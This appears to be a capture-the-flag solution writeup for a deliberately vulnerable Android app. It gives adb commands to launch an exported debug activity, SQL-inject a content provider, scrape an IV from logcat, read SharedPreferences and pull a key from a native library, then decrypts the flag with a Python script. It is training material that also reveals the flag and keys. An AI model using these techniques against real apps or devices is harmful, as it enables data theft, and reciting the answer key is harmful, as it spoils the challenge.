# Exploit Chain Writeup (SPOILERS)

> **Flag:** `FLAG{null_4pp_ch41n_c0mpl3t3}`

This application contains 13 distinct vulnerabilities. However, only 5 of them chain together to compromise the vault and decrypt the flag. The remaining 8 are intentional decoys.

### Prerequisites
* Android Emulator (API 30+) with `null.apk` installed.
* ADB (Android Debug Bridge) installed on your host machine.
* Python 3 (with the `pycryptodome` library installed).

---

## Step 1: Exported Debug Activity (Information Leak)
* **Vulnerability:** The `DiagnosticsActivity` is exported without permissions in `AndroidManifest.xml`.
* **Exploit:** Bypass the app's normal UI and launch the activity directly via ADB to leak internal data.

```bash
adb shell am start -n com.nullx.app/.debug.DiagnosticsActivity
```

* **Result:** The screen displays the ContentProvider URI and the debug token: `dbg_9x2b8v`.

---

## Step 2: SQL Injection (Content Provider)
* **Vulnerability:** The `RewardProvider` checks the debug token, but concatenates the `where` clause directly into the SQLite query without sanitization.
* **Exploit:** Query the provider with a `1=1` payload to dump the entire database table. *(Note: Use the backslash `\&` to prevent the shell from breaking the command).*

```bash
adb shell content query --where "1=1" --uri "content://com.nullx.app.provider/rewards?debug=1\&token=dbg_9x2b8v"
```

* **Result:** Dumps the vault table, revealing the encrypted ciphertext. Copy this Base64 string.

---

## Step 3: Insecure Logging (IV Leak)
* **Vulnerability:** The `PulseCrypto` class logs the AES Initialization Vector (IV) in plaintext to Logcat during encryption.
* **Exploit:** Filter the system logs to extract the IV.

```bash
adb logcat -d -s NullCrypto | grep iv=
```

* **Result:** Extracts the hex IV (e.g., `iv=c5f9f5d0...`). Copy this hex string.

---

## Step 4: Insecure Data Storage (Plaintext Key Part B)
* **Vulnerability:** The app is built with `android:debuggable="true"`. Half of the encryption key is stored in plaintext in `SharedPreferences`.
* **Exploit:** Use `run-as` to read the private app data without root.

```bash
adb shell run-as com.nullx.app cat shared_prefs/null_prefs.xml
```

* **Result:** Extracts `key_part_b` (`Z9Y_B_4f8e`).

---

## Step 5: Hardcoded Native Secret (Native Key Part A)
* **Vulnerability:** The other half of the key is hardcoded as a plaintext string inside the C++ native library (`.so` file).
* **Exploit:** Pull the APK, extract the native library, and use `strings` to find the key in the `.rodata` section.

```bash
adb shell pm path com.nullx.app
# (Copy the path returned, e.g., /data/app/.../base.apk)
adb pull /data/app/.../base.apk
unzip base.apk -d apk_extracted
strings apk_extracted/lib/arm64-v8a/libnullapp.so | grep Z9Y
```

* **Result:** Extracts `key_part_a` (`Z9Y_A_7c3a`).

---

## Final Step: Decryption
With the Ciphertext, IV, Key Part A, and Key Part B, combine the keys using SHA-256 and decrypt the flag using AES-CBC.

Create a Python script (`decrypt.py`) and run it:

```python
import hashlib, base64
from Crypto.Cipher import AES

# 1. Combine Key Parts
key_a = b"Z9Y_A_7c3a"
key_b = b"Z9Y_B_4f8e"
key = hashlib.sha256(key_a + key_b).digest()

# 2. Paste the IV and Ciphertext you found in Steps 2 & 3
iv_hex = "PASTE_YOUR_IV_HERE"
ciphertext_b64 = "PASTE_YOUR_CIPHERTEXT_HERE"

# 3. Decrypt
iv = bytes.fromhex(iv_hex)
ct = base64.b64decode(ciphertext_b64)
pt = AES.new(key, AES.MODE_CBC, iv).decrypt(ct)

print("Decrypted Flag:", pt.rstrip(b"\x00").decode())
```

**Expected Output:**
```text
Decrypted Flag: FLAG{null_4pp_ch41n_c0mpl3t3}
```
